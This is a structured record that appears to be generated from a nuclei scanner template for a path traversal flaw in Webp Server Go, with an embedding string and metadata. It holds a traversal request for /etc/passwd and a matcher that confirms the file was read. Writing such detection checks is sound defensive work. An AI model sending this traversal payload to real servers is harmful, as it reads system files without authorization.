# Slot: bd65eacc1611dcd1
## Domain
security/nuclei/high

## Invariant
Webp Server Go - Path Traversal

## Context
tags: webp, webp-server, lfi, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/other/webp-server-lfi.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/../../../../../../../../../../../etc/passwd']

## Gate
- dsl part=body values=["regex('root:.*:0:0:', body)", 'contains(server, "Webp-Server-Go")', 'status_code == 200'] cond=and

## Embedding
7dgB+g3xCgnr8B76Dw8LA+Aa/AMdDyHs9B0P+vjUAOrm+wEE/+8KDRYB7QMC9QQC/v4QEPQOB/cnGvsFAwnSDBEH/gL4CPwJ9iYQEPz+AgUCAPj7BAPuFBwO+fAgBfX+9vr1f9cNAAwEA/fzDwMQAhnpAfT7DPQW/PIfBQUCFRULD/r89Qj4/wzuBeoI+fH0+w7jAgb4+yL499cSCgv8/fn9/CQK0wUJ9+rtCfjt7PzqDP8X9vHlFAL66fv9DObx/fEGAgETCu8zAe8Q3uv65O8B9QEFEekHABQTEOv265Ho9f319/EN+BUbFunr/fwS/e0a8ePq6v0KPgQT7f0UBvENDhEEEvf1BfzcBPcC6SoHEQz/Exn8BAL3AAYVBfwc6gz5JeT5Ff79/w/X9voCDgcB7fwQ+vIfCQXq6+wTAJMFLgvhAhzr9QkFCPrxAg0JDQL3/gFEAw0O9A4MBfwJGfgH+BgA7fD0BO4DBNQS/AkHCgbw/AgUC+Hf/gQEEAry

## Metadata
- source: marked
- severity: high
